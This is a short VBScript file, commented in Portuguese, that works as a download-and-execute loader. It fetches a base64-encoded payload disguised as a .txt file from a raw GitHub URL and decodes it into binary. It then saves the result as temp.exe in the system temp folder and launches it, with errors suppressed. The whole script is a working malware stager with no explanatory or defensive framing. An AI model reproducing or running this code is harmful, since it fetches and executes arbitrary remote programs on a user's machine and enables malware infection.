' URL do arquivo .txt no GitHub (Raw)
base64URL = "https://raw.githubusercontent.com/minhaclaro79-lab/test-lab/refs/heads/main/meu_programa.txt"

' Função para baixar conteúdo de URL
Function DownloadURL(url)
    Dim http, result
    Set http = CreateObject("MSXML2.XMLHTTP")
    http.Open "GET", url, False
    http.Send
    If http.Status = 200 Then
        result = http.responseText
    Else
        WScript.Echo "Erro ao baixar arquivo: " & http.Status
        WScript.Quit
    End If
    DownloadURL = result
End Function

' Função para executar código em memória (.NET Assembly)
Sub ExecuteBase64InMemory(base64Text)
    Dim shell, tempFile
    On Error Resume Next

    ' Criar assembly e rodar — só funciona com .NET executáveis
    Dim xml, node, bytes
    Set xml = CreateObject("MSXML2.DOMDocument.6.0")
    Set node = xml.createElement("base64")
    node.DataType = "bin.base64"
    node.Text = base64Text
    bytes = node.NodeTypedValue

    ' Criar Stream e executar
    Dim stream
    Set stream = CreateObject("ADODB.Stream")
    stream.Type = 1 ' binário
    stream.Open
    stream.Write bytes

    ' Infelizmente VBScript não consegue carregar Assembly direto — precisa salvar
    tempFile = CreateObject("Scripting.FileSystemObject").GetSpecialFolder(2) & "\temp.exe"
    stream.SaveToFile tempFile, 2
    stream.Close

    Set shell = CreateObject("WScript.Shell")
    shell.Run Chr(34) & tempFile & Chr(34), 1, false
End Sub

' --- Execução ---
base64Text = DownloadURL(base64URL)
ExecuteBase64InMemory base64Text
